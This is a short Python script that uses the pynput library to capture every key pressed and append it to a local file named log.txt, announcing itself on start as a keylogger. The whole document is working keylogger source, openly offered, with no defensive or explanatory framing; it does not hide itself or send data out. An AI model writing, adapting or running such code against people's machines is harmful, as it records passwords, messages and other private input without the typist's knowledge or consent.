from pynput.keyboard import Listener

#function t0 log keystrokes
def log_keystroke(key):
    key = str(key).replace("'","")#clean up key format
    with open("log.txt","a")as log_file:
        log_file.write(key + "\n")

 #function tomstart lsitening keystrokes
def start_logging():
    with Listener(on_press=log_keystroke) as listener:
        listener.join()

if __name__ == "__main__":
    print("[+] Keylogger is running... (Press CTRL+C to stop)")
    start_logging()             